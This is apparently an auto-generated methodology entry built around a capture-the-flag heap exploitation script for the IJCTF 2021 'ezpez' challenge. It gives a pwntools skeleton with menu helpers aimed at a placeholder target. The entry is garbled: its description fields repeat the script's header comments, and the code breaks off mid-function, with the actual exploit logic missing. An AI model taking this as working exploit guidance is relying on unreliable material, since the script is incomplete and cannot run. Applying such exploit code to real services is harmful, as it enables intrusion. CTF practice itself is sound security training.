# ezpez.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-810CDEE63D414835`
> Repository: nobodyisnobody/write-ups
> Original path: IJCTF.2021/pwn/ezpez/ezpez.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/IJCTF.2021/pwn/ezpez/ezpez.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** IJCTF.2021
**Difficulty:** 

## Description

!/usr/bin/env python3 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host {target_ip} --port 10250 ./ezpez Set up pwntools for the correct architecture

## Concept

!/usr/bin/env python3 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host {target_ip} --port 10250 ./ezpez Set up pwntools for the correct architecture

## Objective

Use the documented ezpez.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- ezpez.exploit
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 -*- coding: utf-8 -*- This exploit template was generated via: $ pwn template --host {target_ip} --port 10250 ./ezpez Set up pwntools for the correct architecture

**Expected:** The script's inputs and assumptions match the target.

### exploitation: ezpez.exploit

Run the documented ezpez.exploit script with challenge-specific values.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template --host {target_ip} --port 10250 ./ezpez
from pwn import *
context.update(arch="amd64", os="linux")
context.log_level = 'error'

# Set up pwntools for the correct architecture
exe = context.binary = ELF('./ezpez')
libc = ELF('./libc.so.6')

host = args.HOST or '{target_ip}'
port = int(args.PORT or 10250)

def add(type, data):
  io.sendlineafter('>> ', '1')
  io.sendlineafter('> ', str(type))
  io.sendlineafter('number: ',str(data))

def free(type):
  io.sendlineafter('>> ', '2')
  io.sendlineafter('> ', str(type))

def show(type):
  io.sendlineafter('>> ', '3')
  io.sendlineafter('> ', str(type))

def tohex(val, nbits):
  return hex((val + (1 > ', '4')

io.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `IJCTF.2021/pwn/ezpez/ezpez.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/IJCTF.2021/pwn/ezpez/ezpez.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
